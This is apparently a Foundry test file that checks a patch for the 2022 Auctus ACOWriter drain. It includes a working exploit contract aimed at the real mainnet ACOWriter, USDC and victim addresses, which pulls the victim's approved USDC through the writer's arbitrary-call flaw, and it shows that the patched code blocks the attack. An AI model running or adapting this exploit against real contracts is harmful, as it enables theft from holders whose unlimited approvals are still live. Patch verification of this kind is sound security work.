// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the Auctus ACOWriter drain (Mar 2022).
//
// The fix (patch/fix.diff): ACOWriter.write() requires `exchangeAddress` to be the 0x
// Exchange v3 contract (a constant), instead of `call`ing whatever address the caller
// names with whatever calldata the caller supplies. This backports ACOWriterV2's fixed
// exchange to the vulnerable contract. The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/ACOWriter.sol) compiled
// with the on-chain contract's exact compiler settings, immutables carried over; it is
// built by crypto-training's scripts/build-poc-patch.mjs and is the same code the EVM
// Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2022-03-Auctus_exp --match-path test/Auctus_patch.sol -vv

interface IACOWriter {
    function write(address acoToken, uint256 collateralAmount, address exchangeAddress, bytes memory exchangeData)
        external
        payable;
}

interface IERC20Like {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function transferFrom(address, address, uint256) external returns (bool);
}

address constant ACOWRITER = 0xE7597F774fD0a15A617894dc39d45A28B97AFa4f;
address constant USDC = 0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48;
address constant VICTIM_HOLDER = 0xCB32033c498b54818e58270F341e5f6a3bce993B;
address constant ZRX_EXCHANGE = 0x61935CbDd02287B511119DDb11Aeb42F1593b7Ef; // 0x Exchange v3
address constant ERC20_PROXY = 0x95E6F48254609A6ee006F7D493c8e5fB97094ceF; // 0x v3 ERC20Proxy (ACOWriter.erc20proxy)

/// The attack from test/Auctus_exp.sol (MockACOToken + ContractTest.test()), moved into its
/// own contract so it can run against both versions. It is its own fake acoToken.
contract AuctusAttacker {
    function collateral() external pure returns (address) {
        return address(0);
    }

    function strikeAsset() external view returns (address) {
        return address(this);
    }

    function mintToPayable(address) external payable returns (uint256) {
        return 1;
    }

    function balanceOf(address) external pure returns (uint256) {
        return 1;
    }

    function approve(address, uint256) external pure returns (bool) {
        return true;
    }

    function transfer(address, uint256) external pure returns (bool) {
        return true;
    }

    function run() external payable {
        uint256 amount = IERC20Like(USDC).balanceOf(VICTIM_HOLDER);
        bytes memory exchangeData = abi.encodeWithSelector(
            bytes4(keccak256("transferFrom(address,address,uint256)")), VICTIM_HOLDER, msg.sender, amount
        );
        IACOWriter(ACOWRITER).write{value: 1}(address(this), 1, USDC, exchangeData);
    }
}

/// Minimal ERC20 used for the honest-user flow (option token and premium token).
contract MiniToken {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;

    function mint(address to, uint256 amount) public {
        balanceOf[to] += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transfer(address to, uint256 amount) external returns (bool) {
        balanceOf[msg.sender] -= amount;
        balanceOf[to] += amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        allowance[from][msg.sender] -= amount;
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        return true;
    }
}

/// An ETH-collateral option token: like ACOToken.mintToPayable, it mints the options to the
/// caller (the writer) and books the collateral for `account`.
contract MockEthCallAco is MiniToken {
    address public strikeAsset;
    mapping(address => uint256) public collateralOf;

    constructor(address _strikeAsset) {
        strikeAsset = _strikeAsset;
    }

    function collateral() external pure returns (address) {
        return address(0);
    }

    function mintToPayable(address account) external payable {
        collateralOf[account] += msg.value;
        mint(msg.sender, msg.value);
    }
}

/// Stand-in for the 0x v3 ERC20Proxy: moves tokens the owner approved to it.
contract MockErc20Proxy {
    function transferFrom(address token, address from, address to, uint256 amount) external {
        IERC20Like(token).transferFrom(from, to, amount);
    }
}

/// Stand-in for the 0x v3 Exchange filling a maker's bid for the options: the taker's option
/// tokens go to the maker through the ERC20Proxy, the maker's premium goes to the taker.
contract MockZrxExchange {
    function fill(address aco, uint256 acoAmount, address premiumToken, uint256 premium, address maker) external {
        MockErc20Proxy(ERC20_PROXY).transferFrom(aco, msg.sender, maker, acoAmount);
        IERC20Like(premiumToken).transfer(msg.sender, premium);
    }
}

contract AuctusPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xe7597f774fd0a15a617894dc39d45a28b97afa4f.hex";
    address attackerEOA = makeAddr("attacker");

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", 14_460_635);
        vm.label(ACOWRITER, "ACOWriter");
        vm.label(USDC, "USDC");
        vm.label(VICTIM_HOLDER, "VictimHolder");
    }

    function _applyPatch() internal {
        vm.etch(ACOWRITER, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _attack() internal returns (AuctusAttacker attacker) {
        attacker = new AuctusAttacker();
        vm.deal(attackerEOA, 1 ether);
        vm.prank(attackerEOA);
        attacker.run{value: 1}();
    }

    /// Control: on the original code the attack pulls the victim's whole USDC balance.
    function test_vulnerable_exploitDrainsApprovedUsdc() public {
        uint256 victimBefore = IERC20Like(USDC).balanceOf(VICTIM_HOLDER);
        _attack();
        uint256 stolen = IERC20Like(USDC).balanceOf(attackerEOA);
        emit log_named_decimal_uint("vulnerable: victim USDC before", victimBefore, 6);
        emit log_named_decimal_uint("vulnerable: attacker USDC after", stolen, 6);
        assertEq(stolen, victimBefore, "attacker takes the victim's whole balance");
        assertEq(IERC20Like(USDC).balanceOf(VICTIM_HOLDER), 0, "victim drained");
        assertGt(stolen, 600_000e6);
    }

    /// The patched writer: the same attack reverts at the exchange check; no USDC moves.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 victimBefore = IERC20Like(USDC).balanceOf(VICTIM_HOLDER);
        uint256 allowanceBefore = IERC20Like(USDC).allowance(VICTIM_HOLDER, ACOWRITER);
        AuctusAttacker attacker = new AuctusAttacker();
        vm.deal(attackerEOA, 1 ether);
        vm.prank(attackerEOA);
        vm.expectRevert(bytes("ACOWriter::write: Invalid exchange"));
        attacker.run{value: 1}();

        emit log_named_decimal_uint("patched: victim USDC after", IERC20Like(USDC).balanceOf(VICTIM_HOLDER), 6);
        emit log_named_decimal_uint("patched: attacker USDC after", IERC20Like(USDC).balanceOf(attackerEOA), 6);
        assertEq(IERC20Like(USDC).balanceOf(VICTIM_HOLDER), victimBefore, "victim keeps its USDC");
        assertEq(IERC20Like(USDC).balanceOf(attackerEOA), 0, "attacker gets nothing");
        assertEq(IERC20Like(USDC).allowance(VICTIM_HOLDER, ACOWRITER), allowanceBefore, "allowance untouched");
        assertEq(allowanceBefore, type(uint256).max, "the victim's unlimited approval is still live");
    }

    /// The patched writer still does its job: an honest user writes ETH-collateral options
    /// and sells them through the 0x exchange in one call, receiving the premium.
    function test_patched_writeAndSellThroughZrxStillWorks() public {
        _applyPatch();
        vm.etch(ZRX_EXCHANGE, address(new MockZrxExchange()).code);
        vm.etch(ERC20_PROXY, address(new MockErc20Proxy()).code);
        MiniToken premium = new MiniToken();
        MockEthCallAco aco = new MockEthCallAco(address(premium));
        address maker = makeAddr("maker");
        premium.mint(ZRX_EXCHANGE, 50e6); // the maker's premium, escrowed in the order fill

        address alice = makeAddr("alice");
        vm.deal(alice, 1 ether);
        bytes memory zrxData = abi.encodeCall(MockZrxExchange.fill, (address(aco), 1 ether, address(premium), 50e6, maker));
        vm.prank(alice);
        IACOWriter(ACOWRITER).write{value: 1 ether}(address(aco), 1 ether, ZRX_EXCHANGE, zrxData);

        assertEq(aco.collateralOf(alice), 1 ether, "alice's ETH is booked as her collateral");
        assertEq(aco.balanceOf(maker), 1 ether, "the options were sold to the maker");
        assertEq(premium.balanceOf(alice), 50e6, "alice receives the premium");
        assertEq(aco.balanceOf(ACOWRITER), 0, "writer keeps no options");
        assertEq(premium.balanceOf(ACOWRITER), 0, "writer keeps no premium");
        assertEq(alice.balance, 0, "all ETH went to collateral");

        // Any other exchange address is refused, even with a genuine option token.
        vm.deal(alice, 1 ether);
        vm.prank(alice);
        vm.expectRevert(bytes("ACOWriter::write: Invalid exchange"));
        IACOWriter(ACOWRITER).write{value: 1 ether}(address(aco), 1 ether, maker, zrxData);
    }
}
